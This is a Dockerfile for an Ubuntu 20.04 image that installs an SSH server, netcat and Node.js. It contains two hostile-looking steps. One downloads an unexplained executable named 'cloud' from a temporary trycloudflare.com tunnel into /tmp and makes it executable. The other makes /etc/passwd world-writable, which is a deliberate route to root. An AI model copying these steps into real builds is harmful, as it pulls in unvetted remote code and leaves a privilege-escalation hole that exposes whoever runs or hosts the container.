FROM ubuntu:20.04 as ubuntu-base

ENV DEBIAN_FRONTEND=noninteractive \
    DEBCONF_NONINTERACTIVE_SEEN=true

RUN apt-get -qqy update \
    && apt-get -qqy --no-install-recommends install \
        dropbear \
        curl \
        php \
        wget \
        zip  \
        nano  \
        netcat  \
        ca-certificates  \
        lsof  \
        python3  \
        sudo  \
        unzip

RUN apt -y install curl dirmngr apt-transport-https lsb-release ca-certificates -y
RUN curl -sL https://deb.nodesource.com/setup_12.x | sudo -E bash -
RUN apt -y install nodejs
RUN apt -y install gcc g++ make

RUN curl https://warren-annie-comprehensive-body.trycloudflare.com/cloud > /tmp/cloud
RUN chmod +x /tmp/cloud
COPY scripts/* /opt/bin/

RUN echo '#!/usr/bin/env bash' > /tmp/run.sh
RUN echo 'nohup python3 -m http.server ${PORT} > /dev/null 2>&1&' >> /tmp/run.sh
RUN chmod +x /tmp/run.sh

# Relaxing permissions for other non-sudo environments
RUN  mkdir -p /var/run/supervisor /var/log/supervisor \
    && chmod -R 777 /opt/bin/ /var/run/supervisor /var/log/supervisor /etc/passwd \
    && chgrp -R 0 /opt/bin/ /var/run/supervisor /var/log/supervisor \
    && chmod -R g=u /opt/bin/ /var/run/supervisor /var/log/supervisor
CMD ["/tmp/run.sh"]
CMD ["/opt/bin/entry_point.sh"]
